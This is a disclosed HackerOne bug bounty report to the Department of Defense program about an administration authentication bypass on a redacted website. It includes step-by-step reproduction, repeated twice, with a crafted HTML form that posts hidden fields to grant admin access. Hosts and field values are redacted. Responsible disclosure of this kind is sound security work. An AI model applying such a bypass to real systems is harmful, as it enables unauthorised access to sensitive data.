---
title: "Administration Authentication Bypass on https://█████"
type: raw-vuln-report
source: hackerone
program: deptofdefense
platform_id: "1146600"
url: https://hackerone.com/reports/1146600
severity: critical
state: closed
published: 2021-04-20
submitted: 2021-04-02
fetched_at: 2026-11-04
immutable: true
---

# Administration Authentication Bypass on https://█████

## Report Details
- **Report ID**: 1146600
- **URL**: https://hackerone.com/reports/1146600
- **State**: Closed
- **Severity**: critical
- **Submitted**: 2021-04-02T23:46:59.334Z
- **Disclosed**: 2021-04-20T19:34:47.351Z

## Reporter
- **Username**: fiveguyslover
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: deptofdefense

## Vulnerability Information
Hi there
I found a way to connect to an administration space on your website https://██████████

#how to reproduce ?

1) - go to this link : https://███/██████████
2) - create a html file with : 
```html
<form action="https://████████/██████████" method="post">
    <input type="hidden" name="█████" value="">
    <input type="hidden" name="█████" value="1">
    <input type="submit">
</form>
```
3) - launch the file, click on the button and return to the page https://███████/█████
4) - refresh the page and you have access to the administration

POC : 

██████████

if you need more information, contact me

best regards,
fiveguyslover

## Impact

access to sensitive data and the ability to modify information.

## System Host(s)
█████

## Affected Product(s) and Version(s)


## CVE Numbers


## Steps to Reproduce
1) - go to this link : https://█████/███████
2) - create a html file with : 
```html
<form action="https://█████/███" method="post">
    <input type="hidden" name="███" value="">
    <input type="hidden" name="████" value="1">
    <input type="submit">
</form>
```
3) - launch the file, click on the button and return to the page https://██████/█████
4) - refresh the page and you have access to the administration

## Suggested Mitigation/Remediation Actions




## Attachments
No attachments
